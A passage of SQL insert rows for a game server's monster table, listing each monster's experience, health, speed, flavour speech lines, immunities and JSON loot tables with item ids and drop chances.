(13012, 0, 'Black Stag', 0, 142000, 200000, 125, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"29001\",\"count\":\"1\",\"chance\":\"800\"}]', NULL),
(13013, 0, 'Plaguesmith', 0, 125000, 180000, 125, 1, '[\"You are looking a bit feverish!\",\"You don\'t look that good!\",\"Hachoo!\",\"Cough Cough\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"7365\",\"count\":\"1\",\"chance\":\"1100\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13014, 0, 'Elite Spider', 0, 131000, 190000, 125, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"5879\",\"count\":\"1\",\"chance\":\"800\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13015, 0, 'Snake Master', 0, 60000, 400000, 265, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13016, 0, 'Arachnogar', 0, 450000, 1500000, 190, 1, '[\"HUAHAHA!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"39045;41241\",\"count\":\"1\",\"chance\":\"1200\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"20000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"40000\"}]', NULL),
(13017, 0, 'Nerubian', 0, 136000, 200000, 125, 0, '[\"Close your eyes... I want to show you something.\",\"I will haunt you forever!\",\"Pffffrrrrrrrrrrrr.\",\"I will make you scream.\",\"Take a ride with me.\",\"Weeeheeheeeheee!\"]', '[\"invisible\",\"lifedrain\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13018, 0, 'Rahemos', 0, 155000, 210000, 125, 0, '[\"It\'s a kind of magic.\",\"Abrah Kadabrah!\",\"Nothing hidden in my wrappings.\",\"It\'s not a trick, it\'s Rahemos.\",\"Meet my friend from hell.\",\"I will make you believe in magic.\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13019, 0, 'Eldritchbane', 0, 20000000, 10000000, 240, 0, '[\"It\'s a kind of magic.\",\"Abrah Kadabrah!\",\"Nothing hidden in my wrappings.\",\"It\'s not a trick, it\'s Rahemos.\",\"Meet my friend from hell.\",\"I will make you believe in magic.\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"34821\",\"count\":\"1\",\"chance\":\"8000\"}]', NULL),
(13020, 0, 'Defiler', 0, 160000, 225000, 130, 0, '[\"Blubb\",\"Blubb Blubb\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"5899;12401;9967\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13021, 0, 'Nexweaver', 0, 170000, 245000, 190, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"9006\",\"count\":\"1\",\"chance\":\"5\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13022, 0, 'Legendary Warrior', 0, 45000000, 7000000, 115, 0, '[\"Hizzzzzz!\",\"For ze emperor!\",\"You will die zhouzandz deazhz!\"]', '[\"earth\",\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13023, 0, 'Azure Dragon', 0, 170000, 235000, 105, 1, '[\"Screeech!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"10578\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13024, 0, 'Frostbite', 0, 75000000, 15000000, 290, 1, '[\"Screeech!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"21472\",\"count\":\"1\",\"chance\":\"8000\"}]', NULL),
(13025, 0, 'Demon', 0, 162000, 250000, 125, 1, '[\"Your soul will be mine!\",\"MUHAHAHAHA!\",\"CHAMEK ATH UTHUL ARAK!\",\"I SMELL FEEEEAAAAAR!\",\"Your resistance is futile!\"]', '[\"drown\",\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"36424\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13026, 0, 'Gladiator', 0, 165000, 200000, 200, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13027, 0, 'Dreadlord Azazel', 0, 900000, 3500000, 230, 1, '[\"I SMELL FEEEEAAAAAR!\",\"Your soul will be mine!\"]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"39045;36280\",\"count\":\"1\",\"chance\":\"1200\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"20000\"},{\"id\":\"25391;36282;2361;41241\",\"count\":\"1\",\"chance\":\"2500\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"40000\"}]', NULL),
(13028, 0, 'Vexclaw', 0, 142000, 200000, 125, 0, '[\"Gnark!\",\"Crrrck!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"10562\",\"count\":1,\"chance\":\"5000\"},{\"id\":\"5910\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13029, 0, 'Venomclaw the Tyrant', 0, 600000, 2000000, 215, 0, '[\"Hizzzzzz!\",\"For ze emperor!\",\"You will die zhouzandz deazhz!\"]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"39045;35233\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"20000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41241;41197;40852;41046;41048;28663;27730\",\"count\":\"1\",\"chance\":\"40000\"}]', NULL),
(13030, 0, 'Little Devil', 0, 155000, 255000, 125, 0, '[]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"41283\",\"count\":\"1\",\"chance\":\"10\"}]', NULL),
(13031, 0, 'Devil Man', 0, 1000000, 3200000, 230, 1, '[\"I SMELL FEEEEAAAAAR!\",\"Your soul will be mine!\"]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"15000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"30000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"25391;36282;2361\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41241;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"10\"}]', NULL),
(13032, 0, 'Ice Lich', 0, 650000, 500000, 215, 0, '[\"Nothing will remain but your scorched bones!\",\"Some like it hot!\",\"It\'s cooking time!\",\"Feel the heat of battle!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"37431\",\"count\":\"1\",\"chance\":\"100\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13033, 0, 'Meghanada', 0, 900000, 6000000, 230, 1, '[]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"9000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"60000\"},{\"id\":\"41592\",\"count\":\"1\",\"chance\":\"1200\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"36158\",\"count\":\"1\",\"chance\":\"2500\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41241;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"60000\"}]', NULL),
(13034, 0, 'Shenlong', 0, 700000, 500000, 215, 0, '[\"Nothing will remain but your scorched bones!\",\"Some like it hot!\",\"It\'s cooking time!\",\"Feel the heat of battle!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"36168\",\"count\":\"1\",\"chance\":\"100\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13035, 0, 'Shenlong Lord', 0, 110000000, 100000000, 290, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13036, 0, 'Jungle Warrior', 0, 790000, 600000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"11259\",\"count\":\"1\",\"chance\":\"400\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13037, 0, 'Dark Sorcerer', 0, 165000, 255000, 165, 0, '[\"Nothing will remain but your scorched bones!\",\"Some like it hot!\",\"It\'s cooking time!\",\"Feel the heat of battle!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"43596\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13038, 0, 'Ise', 0, 80000000, 22000000, 290, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13039, 0, 'Deepling Warrior', 0, 250000, 300000, 165, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"36458\",\"count\":\"1\",\"chance\":\"400\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13040, 0, 'Mutated Visco', 0, 480500, 380000, 215, 0, '[\"Nothing will remain but your scorched bones!\",\"Some like it hot!\",\"It\'s cooking time!\",\"Feel the heat of battle!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13041, 0, 'Acid Hydra', 0, 480500, 380000, 215, 0, '[\"ZZZSSSRRRRR!\",\"TTTSSS!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"38782\",\"count\":\"1\",\"chance\":\"100\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13042, 0, 'Lost Soul', 0, 500500, 430000, 215, 0, '[\"Forgive Meeeee!\",\"Mouuuurn meeee!\",\"Help meeee!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"32408\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13043, 0, 'Demon Visco', 0, 110000000, 85000000, 290, 0, '[\"Nothing will remain but your scorched bones!\",\"Some like it hot!\",\"It\'s cooking time!\",\"Feel the heat of battle!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
